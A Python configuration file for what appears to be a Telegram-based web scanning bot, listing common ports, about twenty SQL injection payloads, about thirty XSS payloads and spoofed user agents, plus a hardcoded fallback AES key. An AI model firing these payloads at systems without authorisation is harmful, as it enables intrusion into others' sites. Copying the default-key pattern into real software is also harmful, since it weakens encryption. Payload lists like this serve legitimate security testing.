import os

class Config:
    ADMIN_ID = int(os.getenv('ADMIN_USER_ID', '0'))
    
    TELEGRAM_BOT_TOKEN = os.getenv('TELEGRAM_BOT_TOKEN')
    
    DATABASE_FILE = 'bot_database.db'
    
    AES_KEY = os.getenv('AES_ENCRYPTION_KEY', 'default-key-change-this-32bytes!')
    
    COMMON_PORTS = [21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 3306, 3389, 5432, 8080, 8443]
    
    SQL_PAYLOADS = [
        "' OR '1'='1",
        "' OR 1=1--",
        "admin' --",
        "' UNION SELECT NULL--",
        "1' AND '1'='1",
        "' OR 'a'='a",
        "') OR ('1'='1",
        "' OR '1'='1' /*",
        "1' ORDER BY 1--",
        "1' ORDER BY 2--",
        "1' ORDER BY 3--",
        "' UNION ALL SELECT NULL--",
        "' UNION ALL SELECT NULL,NULL--",
        "' AND 1=0 UNION ALL SELECT 'admin','81dc9bdb52d04dc20036dbd8313ed055",
        "admin'#",
        "admin'/*",
        "' or 1=1#",
        "' or 1=1-- -",
        "' or 1=1/*",
        "') or '1'='1--",
        "') or ('1'='1--"
    ]
    
    XSS_PAYLOADS = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg/onload=alert('XSS')>",
        "javascript:alert('XSS')",
        "<iframe src=javascript:alert('XSS')>",
        "<body onload=alert('XSS')>",
        "<input onfocus=alert('XSS') autofocus>",
        "<select onfocus=alert('XSS') autofocus>",
        "<textarea onfocus=alert('XSS') autofocus>",
        "<marquee onstart=alert('XSS')>",
        "<div onmouseover=alert('XSS')>",
        "'-alert('XSS')-'",
        "';alert('XSS');//",
        "\"><script>alert('XSS')</script>",
        "<ScRiPt>alert('XSS')</ScRiPt>",
        "<script>alert(String.fromCharCode(88,83,83))</script>",
        "<img src=1 onerror=alert('XSS')>",
        "<svg><script>alert('XSS')</script></svg>",
        "<img src=\"javascript:alert('XSS')\">",
        "<img src=x:alert('XSS') onerror=eval(src)>",
        "<<SCRIPT>alert('XSS');//<</SCRIPT>",
        "<IMG SRC=javascript:alert('XSS')>",
        "<IMG \"\"><SCRIPT>alert('XSS')</SCRIPT>\">",
        "<IMG SRC=# onmouseover=\"alert('XSS')\">",
        "<BODY ONLOAD=alert('XSS')>",
        "<EMBED SRC=data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=>",
        "<IFRAME SRC=javascript:alert('XSS')></IFRAME>",
        "';alert(String.fromCharCode(88,83,83))//';",
        "';alert(String.fromCharCode(88,83,83))//--",
        "<IMG SRC=\"jav&#x09;ascript:alert('XSS');\">",
    ]
    
    USER_AGENTS = [
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
    ]
    
    TIMEOUT = 10
    MAX_RETRIES = 3
